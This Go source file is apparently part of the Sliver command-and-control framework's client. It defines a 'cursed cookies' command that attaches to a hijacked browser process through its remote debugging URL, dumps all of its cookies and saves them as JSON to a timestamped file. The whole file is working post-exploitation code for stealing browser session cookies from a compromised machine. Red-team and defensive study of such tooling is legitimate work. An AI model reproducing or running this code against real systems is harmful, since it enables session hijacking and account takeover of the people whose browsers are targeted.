package cursed

import (
	"fmt"
	"os"
	"strings"
	"time"

	"github.com/bishopfox/sliver/client/console"
	"github.com/bishopfox/sliver/client/overlord"
	"github.com/spf13/cobra"
)

func CursedCookiesCmd(cmd *cobra.Command, con *console.SliverClient, args []string) {
	curse := selectCursedProcess(con)
	if curse == nil {
		return
	}
	con.Println()

	cookies, err := overlord.DumpCookies(curse, curse.DebugURL().String())
	if err != nil {
		con.PrintErrorf("Failed to dump cookies: %s\n", err)
		return
	}

	con.PrintInfof("Successfully dumped %d cookies\n", len(cookies))
	if len(cookies) == 0 {
		return
	}
	saveFile, _ := cmd.Flags().GetString("save")
	if saveFile == "" {
		saveFile = fmt.Sprintf("cookies-%s.json", time.Now().Format("20060102150405"))
	}
	jsonCookies := []string{}
	for _, cookie := range cookies {
		jsonCookie, err := cookie.MarshalJSON()
		if err != nil {
			con.PrintErrorf("Failed to marshal cookie: %s\n", err)
			continue
		}
		jsonCookies = append(jsonCookies, string(jsonCookie))
	}
	err = os.WriteFile(saveFile, []byte(strings.Join(jsonCookies, "\n")), 0o600)
	if err != nil {
		con.PrintErrorf("Failed to save cookies: %s\n", err)
		return
	}
	con.PrintInfof("Saved to %s", saveFile)
	con.Println()
}
